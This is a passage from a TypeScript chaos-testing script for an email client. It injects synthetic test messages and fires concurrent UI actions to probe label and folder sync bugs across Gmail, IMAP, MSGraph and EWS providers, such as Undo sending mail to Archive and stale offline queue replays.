      `List-Unsubscribe: <mailto:unsub-w105-imap-${ts}@promo.example?subject=unsubscribe>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 105 IMAP Spam Unsubscribe archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "imap",
      email: imapMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return imapSpamSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave105-spam-trash-unsubscribe-archive-hijack", `${gmailMb.accountId}+${imapMb.accountId}`, "ui-spam-trash-unsubscribe-archive-hijack", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      gmailSpamUnsubClicked: boolean;
      gmailSpamLabelsAfterUnsub: string[];
      gmailTrashUnsubClicked: boolean;
      gmailTrashLabelsAfterUnsub: string[];
      imapSpamUnsubClicked: boolean;
      imapSpamLabelsAfterUnsub: string[];
    }>(ep.adminUrl, "/fault/ui-wave105-spam-trash-unsubscribe-archive-hijack", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      gmailSpamSubject,
      gmailTrashSubject,
      imapAccountId: imapMb.accountId,
      imapEmail: imapMb.email,
      imapSpamSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave105-spam-trash-unsubscribe-archive-hijack", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      gmailSpamSubject,
      gmailTrashSubject,
      imapAccountId: imapMb.accountId,
      imapEmail: imapMb.email,
      imapSpamSubject,
      ...uiRes,
    });

    return `ok=${uiRes.ok} gmailSpam(clicked=${uiRes.gmailSpamUnsubClicked},labels=[${uiRes.gmailSpamLabelsAfterUnsub.join(",")}]) gmailTrash(clicked=${uiRes.gmailTrashUnsubClicked},labels=[${uiRes.gmailTrashLabelsAfterUnsub.join(",")}]) imapSpam(clicked=${uiRes.imapSpamUnsubClicked},labels=[${uiRes.imapSpamLabelsAfterUnsub.join(",")}])`;
  });

  // Trigger a settle sync so any remote server label changes reconcile into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));
}

/**
 * Wave 106: MSGraph & EWS Custom-Folder Thread Trash -> Undo Archive Hijack.
 *
 * Targets `src/services/emailActions.ts:964-1006` (`trashThread` Undo handler) +
 * `src/services/email/msgraphProvider.ts:278-281` + `src/services/email/ewsProvider.ts:294-297`.
 *
 * A thread living in a user-created Exchange folder is moved to Trash and the user immediately
 * clicks "Undo". The Undo handler only restores INBOX/SPAM labels and calls
 * `provider.removeLabel(threadId, "TRASH")`, which on Exchange hardcodes `moveAll(ids, "archive")`.
 * The message should return to its original custom folder, not be dumped into Archive.
 */
async function runWave106UiExchangeCustomFolderTrashUndo(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 106: MSGraph & EWS Custom-Folder Trash -> Undo Archive Hijack ===");
  const ep = manifest.endpoints;
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  if (!graphMb || !ewsMb) return;

  const ts = Date.now();
  const short = String(ts).slice(-5);
  const graphFolderName = `W106GraphProj${short}`;
  const ewsFolderName = `W106EwsProj${short}`;
  const graphSubject = `[W106-Graph-CustomFolder-TrashUndo-${ts}]`;
  const ewsSubject = `[W106-EWS-CustomFolder-TrashUndo-${ts}]`;
  let graphFolderId = "";
  let ewsFolderId = "";

  const makeRaw = (kind: string, email: string, subject: string): string =>
    [
      `From: Wave106 ${kind} Project Sender <w106-${kind}-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave106-${kind}-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 106 ${kind} custom-folder Trash->Undo archive hijack probe.`,
    ].join("\r\n");

  for (const target of [
    { mb: graphMb, folderName: graphFolderName, subject: graphSubject },
    { mb: ewsMb, folderName: ewsFolderName, subject: ewsSubject },
  ]) {
    await safeAttack("wave106-create-folder", target.mb.accountId, `${target.mb.providerKind}-create-folder-wave106`, async () => {
      const res = await adminFaultJson<{ ok: boolean; folderId: string }>(ep.adminUrl, "/fault/create-exchange-folder", {
        providerKind: target.mb.providerKind,
        email: target.mb.email,
        folderName: target.folderName,
      });
      if (target.mb.providerKind === "msgraph") graphFolderId = res.folderId ?? "";
      else ewsFolderId = res.folderId ?? "";
      return `${target.folderName}=${res.folderId}`;
    });
    const folderId = target.mb.providerKind === "msgraph" ? graphFolderId : ewsFolderId;
    await safeAttack("wave106-inject", target.mb.accountId, `${target.mb.providerKind}-inject-wave106-custom-folder`, async () => {
      const res = await adminFaultJson<{ ok: boolean; injectedId: string; injectedFolderId: string }>(
        ep.adminUrl,
        "/fault/inject-raw-exchange-folder",
        {
          providerKind: target.mb.providerKind,
          email: target.mb.email,
          folderId,
          rawBase64: Buffer.from(makeRaw(target.mb.providerKind, target.mb.email, target.subject), "utf8").toString("base64"),
        },
      );
      if (!res.ok) throw new Error(`inject into custom folder failed: ${JSON.stringify(res)}`);
      return target.subject;
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave106-exchange-custom-folder-trash-undo", `${graphMb.accountId}+${ewsMb.accountId}`, "ui-exchange-custom-folder-trash-undo", async () => {
    const params = {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphFolderName,
      graphFolderId,
      graphSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsFolderName,
      ewsFolderId,
      ewsSubject,
    };
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      graphFolderLabelBefore: string | null;
      graphUndoClicked: boolean;
      graphLabelsAfterUndo: string[];
      ewsFolderLabelBefore: string | null;
      ewsUndoClicked: boolean;
      ewsLabelsAfterUndo: string[];
    }>(ep.adminUrl, "/fault/ui-wave106-exchange-custom-folder-trash-undo", params);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave106-exchange-custom-folder-trash-undo", {
      ...params,
      ...uiRes,
    });

    return `ok=${uiRes.ok} err=${uiRes.error ?? ""} graph(folderLabel=${uiRes.graphFolderLabelBefore},undo=${uiRes.graphUndoClicked},labels=[${uiRes.graphLabelsAfterUndo.join(",")}]) ews(folderLabel=${uiRes.ewsFolderLabelBefore},undo=${uiRes.ewsUndoClicked},labels=[${uiRes.ewsLabelsAfterUndo.join(",")}])`;
  });

  // Settle sync so the remote server location reconciles back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));
}


async function runWave107ConcurrentThreadMutations(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 107: Chaotic Concurrent Thread Mutations ===");
  const ep = manifest.endpoints;
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!imapMb) return;

  const ts = Date.now();
  const subject = `[W107-Concurrent-${ts}]`;
  
  const makeRaw = (email: string, subj: string): string =>
    [
      `From: Wave107 Sender <w107-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subj}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave107-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 107 concurrent UI operations.`,
    ].join("\r\n");

  await safeAttack("wave107-inject", imapMb.accountId, "imap-inject-wave107", async () => {
    const res = await adminFaultJson<{ ok: boolean; injectedId: string }>(
      ep.adminUrl,
      "/fault/inject-raw",
      {
        providerKind: "imap",
        email: imapMb.email,
        rawBase64: Buffer.from(makeRaw(imapMb.email, subject), "utf8").toString("base64"),
      },
    );
    if (!res.ok) throw new Error(`inject failed: ${JSON.stringify(res)}`);
    return subject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  await safeAttack("wave107-bombard", imapMb.accountId, "ui-concurrent-bombard", async () => {
    const promises = [
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-trash-thread", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-pin-thread", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-mute-thread", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFault(ep.adminUrl, "/fault/trigger-sync"),
    ];
    await Promise.allSettled(promises);
    return "bombarded";
  });
  
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));
}


async function runWave108CalendarConcurrency(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 108: Chaotic Calendar RSVP Concurrency ===");
  const ep = manifest.endpoints;
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!imapMb) return;

  const ts = Date.now();
  const subject = `[W108-Calendar-${ts}]`;
  
  const icsData = [
    "BEGIN:VCALENDAR",
    "VERSION:2.0",
    "PRODID:-//SuiteMail Chaos//EN",
    "BEGIN:VEVENT",
    `UID:w108-${ts}@example.test`,
    "DTSTAMP:20240101T000000Z",
    "DTSTART:20250101T100000Z",
    "DTEND:20250101T110000Z",
    "SUMMARY:Wave 108 Meeting",
    "END:VEVENT",
    "END:VCALENDAR"
  ].join("\r\n");

  const makeRaw = (email: string, subj: string): string => {
    return [
      `From: Wave108 Sender <w108-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subj}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave108-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: multipart/mixed; boundary="boundary-w108"`,
      ``,
      `--boundary-w108`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 108 calendar invite.`,
      `--boundary-w108`,
      `Content-Type: text/calendar; method=REQUEST; charset=UTF-8`,
      `Content-Transfer-Encoding: 8bit`,
      ``,
      icsData,
      `--boundary-w108--`
    ].join("\r\n");
  };

  await safeAttack("wave108-inject", imapMb.accountId, "imap-inject-wave108", async () => {
    const res = await adminFaultJson<{ ok: boolean; injectedId: string }>(
      ep.adminUrl,
      "/fault/inject-raw",
      {
        providerKind: "imap",
        email: imapMb.email,
        rawBase64: Buffer.from(makeRaw(imapMb.email, subject), "utf8").toString("base64"),
      },
    );
    if (!res.ok) throw new Error(`inject failed: ${JSON.stringify(res)}`);
    return subject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  await safeAttack("wave108-bombard", imapMb.accountId, "ui-calendar-concurrent-bombard", async () => {
    const promises = [
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-calendar-invite-rsvp", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-trash-thread", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFault(ep.adminUrl, "/fault/trigger-sync"),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-pin-thread", { accountId: imapMb.accountId, email: imapMb.email, subject })
    ];
    await Promise.allSettled(promises);
    return "bombarded";
  });
  
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));
}


async function runWave109SearchSettingsAttachmentConcurrency(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 109: Chaotic Search, Settings & Attachments Concurrency ===");
  const ep = manifest.endpoints;
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!imapMb) return;

  const ts = Date.now();
  const subject = `[W109-Concurrent-${ts}]`;
  
  const makeRaw = (email: string, subj: string): string => {
    return [
      `From: Wave109 Sender <w109-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subj}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave109-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: multipart/mixed; boundary="boundary-w109"`,
      ``,
      `--boundary-w109`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 109 concurrency testing.`,
      `--boundary-w109`,
      `Content-Type: text/plain; name="attachment.txt"`,
      `Content-Disposition: attachment; filename="attachment.txt"`,
      ``,
      `Attachment data`,
      `--boundary-w109--`
    ].join("\r\n");
  };

  await safeAttack("wave109-inject", imapMb.accountId, "imap-inject-wave109", async () => {
    const res = await adminFaultJson<{ ok: boolean; injectedId: string }>(
      ep.adminUrl,
      "/fault/inject-raw",
      {
        providerKind: "imap",
        email: imapMb.email,
        rawBase64: Buffer.from(makeRaw(imapMb.email, subject), "utf8").toString("base64"),
      },
    );
    if (!res.ok) throw new Error(`inject failed: ${JSON.stringify(res)}`);
    return subject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  await safeAttack("wave109-bombard", imapMb.accountId, "ui-search-settings-concurrent-bombard", async () => {
    const promises = [
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-search-bulk-select", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-settings-people-autocomplete-leak", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-attachment-move-rekey", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-trash-thread", { accountId: imapMb.accountId, email: imapMb.email, subject }),
      adminFault(ep.adminUrl, "/fault/trigger-sync"),
    ];
    await Promise.allSettled(promises);
    return "bombarded";
  });
  
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));
}

/**
 * Wave 110: MSGraph & EWS Archive on Trash & Spam Threads Silent Remote No-Op & Divergence.
 *
 * Targets `src/services/email/msgraphProvider.ts:191-194` & `46-63` (`MsGraphProvider.archive`),
 * `src/services/email/ewsProvider.ts:191-194` & `42-59` (`EwsProvider.archive`), and
 * `src/services/emailActions.ts:213-221` (`applyLocalDbUpdate` deletes `TRASH` & `SPAM`).
 *
 * Clicking `Archive (e)` on a Trash or Spam thread strips TRASH/SPAM in local SQLite and
 * removes the thread from Trash/Spam view with a "Conversation archived" toast, yet both
 * Exchange providers pass `onlyLabelId = "INBOX"` to `this.messageIds()`, returning `[]`
 * and silently skipping `moveAll(ids, "archive")`. The message remains trapped in Deleted
 * Items / Junk Email on the remote Exchange server.
 */
async function runWave110UiExchangeTrashSpamArchiveNoop(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 110: MSGraph & EWS Archive on Trash & Spam Silent Remote No-Op ===");
  const ep = manifest.endpoints;
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  if (!graphMb || !ewsMb) return;

  const ts = Date.now();
  const graphTrashSubject = `[W110-Graph-TrashArchive-${ts}]`;
  const graphSpamSubject = `[W110-Graph-SpamArchive-${ts}]`;
  const ewsTrashSubject = `[W110-EWS-TrashArchive-${ts}]`;
  const ewsSpamSubject = `[W110-EWS-SpamArchive-${ts}]`;

  const makeRaw = (tag: string, email: string, subject: string): string =>
    [
      `From: Wave110 ${tag} Sender <w110-${tag}-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave110-${tag}-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 110 ${tag} Trash/Spam->Archive silent remote no-op probe.`,
    ].join("\r\n");

  const injectSeeds = [
    { mb: graphMb, tag: "graph-trash", subject: graphTrashSubject },
    { mb: graphMb, tag: "graph-spam", subject: graphSpamSubject },
    { mb: ewsMb, tag: "ews-trash", subject: ewsTrashSubject },
    { mb: ewsMb, tag: "ews-spam", subject: ewsSpamSubject },
  ];

  for (const seed of injectSeeds) {
    await safeAttack("wave110-inject", seed.mb.accountId, `${seed.mb.providerKind}-inject-${seed.tag}`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: seed.mb.providerKind,
        email: seed.mb.email,
        rawBase64: Buffer.from(makeRaw(seed.tag, seed.mb.email, seed.subject), "utf8").toString("base64"),
      });
      return seed.subject;
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave110-exchange-trash-spam-archive-noop", `${graphMb.accountId}+${ewsMb.accountId}`, "ui-exchange-trash-spam-archive-noop", async () => {
    const params = {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphTrashSubject,
      graphSpamSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsTrashSubject,
      ewsSpamSubject,
    };
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      graphTrash: {
        setupLabelsBeforeArchive: string[];
        archiveClicked: boolean;
        labelsAfterArchive: string[];
        messageFolderAfterArchive: string | null;
      };
      graphSpam: {
        setupLabelsBeforeArchive: string[];
        archiveClicked: boolean;
        labelsAfterArchive: string[];
        messageFolderAfterArchive: string | null;
      };
      ewsTrash: {
        setupLabelsBeforeArchive: string[];
        archiveClicked: boolean;
        labelsAfterArchive: string[];
        messageFolderAfterArchive: string | null;
      };
      ewsSpam: {
        setupLabelsBeforeArchive: string[];
        archiveClicked: boolean;
        labelsAfterArchive: string[];
        messageFolderAfterArchive: string | null;
      };
    }>(ep.adminUrl, "/fault/ui-wave110-exchange-trash-spam-archive-noop", params);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave110-exchange-trash-spam-archive-noop", {
      ...params,
      ...uiRes,
    });

    return `ok=${uiRes.ok} err=${uiRes.error ?? ""} graphTrash(clicked=${uiRes.graphTrash.archiveClicked},labels=[${uiRes.graphTrash.labelsAfterArchive.join(",")}],folder=${uiRes.graphTrash.messageFolderAfterArchive}) graphSpam(clicked=${uiRes.graphSpam.archiveClicked},labels=[${uiRes.graphSpam.labelsAfterArchive.join(",")}],folder=${uiRes.graphSpam.messageFolderAfterArchive}) ewsTrash(clicked=${uiRes.ewsTrash.archiveClicked},labels=[${uiRes.ewsTrash.labelsAfterArchive.join(",")}],folder=${uiRes.ewsTrash.messageFolderAfterArchive}) ewsSpam(clicked=${uiRes.ewsSpam.archiveClicked},labels=[${uiRes.ewsSpam.labelsAfterArchive.join(",")}],folder=${uiRes.ewsSpam.messageFolderAfterArchive})`;
  });

  // Trigger a settle sync so any remote state reconciles
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));
}

/**
 * Wave 111: Offline Archive & Trash Toast "Undo" Leaves Zombie `pending_operations`
 * That Re-Archive / Re-Trash Undone Threads Upon Reconnect.
 *
 * Targets:
 * - `src/services/emailActions.ts:703-734` (`executeEmailAction` enqueues `"archive"`/`"trash"`
 *   into `pending_operations` when `!useUIStore.getState().isOnline` or on retryable error).
 * - `src/services/emailActions.ts:849-909` (`archiveThread` Undo) & `944-1012` (`trashThread` Undo):
 *   Restores local SQLite labels on Undo, NEVER deletes/cancels the queued `pending_operations`
 *   row, and calls `provider.addLabel`/`removeLabel` directly ignoring `isOnline`.
 * - `src/App.tsx:167-170` + `src/services/queue/queueProcessor.ts:30-115`:
 *   On reconnect (`online` event -> `triggerQueueFlush()`), `processQueue()` replays the stale
 *   queued `archive`/`trash` ops against the remote server (and IMAP local CRDT labels), silently
 *   re-archiving / re-trashing threads the user explicitly clicked "Undo" on!
 */
async function runWave111UiOfflineUndoZombieQueue(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 111: Offline Archive & Trash Toast Undo Zombie pending_operations Replay ===");
  const ep = manifest.endpoints;
  const targetKinds: Array<"gmail" | "msgraph" | "ews" | "imap"> = ["gmail", "msgraph", "ews", "imap"];
  const mailboxes = targetKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is NonNullable<typeof m> => Boolean(m));
  if (mailboxes.length === 0) return;

  const ts = Date.now();
  const makeRaw = (tag: string, email: string, subject: string): string =>
    [
      `From: Wave111 ${tag} Sender <w111-${tag}-${ts}@example.test>`,
      `To: ${email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave111-${tag}-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 111 ${tag} offline archive/trash undo zombie queue probe.`,
    ].join("\r\n");

  const targets = mailboxes.map((mb) => ({
    accountId: mb.accountId,
    providerKind: mb.providerKind as "gmail" | "msgraph" | "ews" | "imap",
    email: mb.email,
    archiveSubject: `[W111-${mb.providerKind}-OfflineArchiveRepro-${ts}]`,
    trashSubject: `[W111-${mb.providerKind}-OfflineTrashRepro-${ts}]`,
  }));

  for (const t of targets) {
    for (const [kind, subject] of [
      ["archive", t.archiveSubject],
      ["trash", t.trashSubject],
    ] as const) {
      await safeAttack("wave111-inject", t.accountId, `${t.providerKind}-inject-${kind}`, async () => {
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: t.providerKind,
          email: t.email,
          rawBase64: Buffer.from(makeRaw(`${t.providerKind}-${kind}`, t.email, subject), "utf8").toString("base64"),
        });
        return subject;
      });
    }
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack(
    "wave111-offline-undo-zombie-queue",
    targets.map((t) => t.accountId).join("+"),
    "ui-offline-undo-zombie-queue",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          accountId: string;
          providerKind: string;
          action: string;
          subject: string;
          actionClicked: boolean;
          undoClicked: boolean;
          labelsAfterOfflineUndo: string[];
          pendingOpsAfterOfflineUndo: string[];
          labelsAfterReconnect: string[];
          pendingOpsAfterReconnect: string[];
        }>;
      }>(ep.adminUrl, "/fault/ui-wave111-offline-undo-zombie-queue", { targets });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave111-offline-undo-zombie-queue", uiRes);

      const summary = uiRes.cases
        .map(
          (c) =>
            `${c.providerKind}:${c.action}(undo=${c.undoClicked},zombies=[${c.pendingOpsAfterOfflineUndo.join(",")}],postReconnect=[${c.labelsAfterReconnect.join(",")}])`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );

  // Trigger a settle sync so remote server mutations reconcile back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_000));
}

/**
 * Wave 112: Offline Gmail `messages.batchModify` Label-Delta Corruption (`executeGmailLabelGroups`).
 *
 * Audits `src/services/gmail/labelActions.ts:11-29` and `src/services/queue/queueProcessor.ts:135-178`:
 * - When 2+ Gmail `archive` or `spam` operations are queued offline and flushed on reconnect,
 *   `executeGmailLabelGroups()` batches them via `messages.batchModify` using `gmailLabelDelta()`.
 * - Unlike `GmailApiProvider.archive()` (`removeLabelIds: ["INBOX", "TRASH", "SPAM"]`) and
 *   `GmailApiProvider.spam(true)` (`addLabelIds: ["SPAM"], removeLabelIds: ["INBOX", "TRASH"]`),
 *   `gmailLabelDelta()` only strips `["INBOX"]` — omitting `"TRASH"` and `"SPAM"`.
 * - Result: offline bulk Archive from Trash/Spam snaps back on next sync, and offline bulk
 *   Mark Spam from Trash leaves messages with BOTH `TRASH` and `SPAM` on Gmail & SQLite.
 */
async function runWave112UiOfflineGmailBatchModifyCorruption(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 112: Offline Gmail batchModify Label-Delta Corruption (Trash/Spam Archive & Trash->Spam) ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  if (!gmailMb) return;

  const ts = Date.now();
  const makeRaw = (tag: string, subject: string): string =>
    [
      `From: Wave112 ${tag} Sender <w112-${tag}-${ts}@example.test>`,
      `To: ${gmailMb.email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave112-${tag}-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 112 ${tag} offline Gmail batchModify label-delta probe.`,
    ].join("\r\n");

  const trashArchiveSubjects: [string, string] = [
    `[W112-Gmail-TrashArchive-A-${ts}]`,
    `[W112-Gmail-TrashArchive-B-${ts}]`,
  ];
  const spamArchiveSubjects: [string, string] = [
    `[W112-Gmail-SpamArchive-A-${ts}]`,
    `[W112-Gmail-SpamArchive-B-${ts}]`,
  ];
  const trashSpamSubjects: [string, string] = [
    `[W112-Gmail-TrashSpam-A-${ts}]`,
    `[W112-Gmail-TrashSpam-B-${ts}]`,
  ];

  const seeds: Array<[string, string]> = [
    ["trash-arc-a", trashArchiveSubjects[0]],
    ["trash-arc-b", trashArchiveSubjects[1]],
    ["spam-arc-a", spamArchiveSubjects[0]],
    ["spam-arc-b", spamArchiveSubjects[1]],
    ["trash-spam-a", trashSpamSubjects[0]],
    ["trash-spam-b", trashSpamSubjects[1]],
  ];

  for (const [tag, subject] of seeds) {
    await safeAttack("wave112-inject", gmailMb.accountId, `gmail-inject-${tag}`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: "gmail",
        email: gmailMb.email,
        rawBase64: Buffer.from(makeRaw(tag, subject), "utf8").toString("base64"),
      });
      return subject;
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack(
    "wave112-offline-gmail-batch-modify",
    gmailMb.accountId,
    "ui-offline-gmail-batch-modify",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          accountId: string;
          email: string;
          scenario: string;
          subject: string;
          actionClicked: boolean;
          labelsAfterOfflineAction: string[];
          pendingOpsAfterOfflineAction: string[];
          labelsAfterReconnect: string[];
          pendingOpsAfterReconnect: string[];
        }>;
      }>(ep.adminUrl, "/fault/ui-wave112-offline-gmail-batch-modify", {
        accountId: gmailMb.accountId,
        email: gmailMb.email,
        trashArchiveSubjects,
        spamArchiveSubjects,
        trashSpamSubjects,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave112-offline-gmail-batch-modify", uiRes);

      const summary = uiRes.cases
        .map(
          (c) =>
            `${c.scenario}(clicked=${c.actionClicked},offline=[${c.labelsAfterOfflineAction.join(",")}],q=[${c.pendingOpsAfterOfflineAction.join(",")}],post=[${c.labelsAfterReconnect.join(",")}])`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );

  // Trigger a settle sync so remote Gmail labels reconcile back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_000));
}

/**
 * Wave 113: Exchange (MSGraph & EWS) Replied-to Inbox Thread (`INBOX` + `SENT`)
 * Archive->Undo & Trash->Undo Sent-Items Hijack.
 *
 * Audits `src/services/emailActions.ts:950-980` (archiveThread Undo),
 * `src/services/emailActions.ts:1041-1080` (trashThread Undo),
 * `src/services/email/msgraphProvider.ts:245-266` (addLabel),
 * `src/services/email/ewsProvider.ts:245-274` (addLabel), and
 * `src/services/microsoft/graphModel.ts:95-102` (MOVE_DESTINATIONS).
 *
 * When a normal replied-to Inbox thread (`thread_labels = ['INBOX', 'SENT']`,
 * received message in `inbox` + user's reply in `sentitems`) is Archived or Trashed
 * and then Undone, `applyRemoteUndoLabelOps()` replays `provider.addLabel(threadId, "INBOX")`
 * followed by `provider.addLabel(threadId, "SENT")` (alphabetical SQLite PK order).
 * On MSGraph and EWS, `addLabel("SENT")` falls through to `moveToFolder(threadId, [], "SENT")`,
 * mapping `"SENT"` -> `"sentitems"` and moving ALL messages in the thread — including the
 * received Inbox email — out of `inbox` and into `Sent Items`. On the next sync, `INBOX` is
 * wiped and the conversation vanishes from Inbox.
 */
async function runWave113UiExchangeRepliedThreadUndoSentHijack(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 113: Exchange (MSGraph & EWS) Replied-Thread Archive/Trash Undo Sent-Items Hijack ===");
  const ep = manifest.endpoints;
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  const targets = [graphMb, ewsMb].filter((m): m is NonNullable<typeof m> => Boolean(m));
  if (targets.length === 0) return;

  const ts = Date.now();

  const makeRepliedPair = (
    email: string,
    tag: string,
    token: string,
  ): { receivedRaw: string; sentReplyRaw: string } => {
    const recvMsgId = `<wave113-recv-${tag}-${ts}@example.test>`;
    const replyMsgId = `<wave113-reply-${tag}-${ts}@example.test>`;
    const receivedRaw = [
      `From: Partner Contact <partner-${tag}@example.test>`,
      `To: ${email}`,
      `Subject: ${token}`,
      `Date: ${new Date(ts - 60_000).toUTCString()}`,
      `Message-ID: ${recvMsgId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 113 received Inbox message for ${token}.`,
    ].join("\r\n");

    const sentReplyRaw = [
      `From: ${email}`,
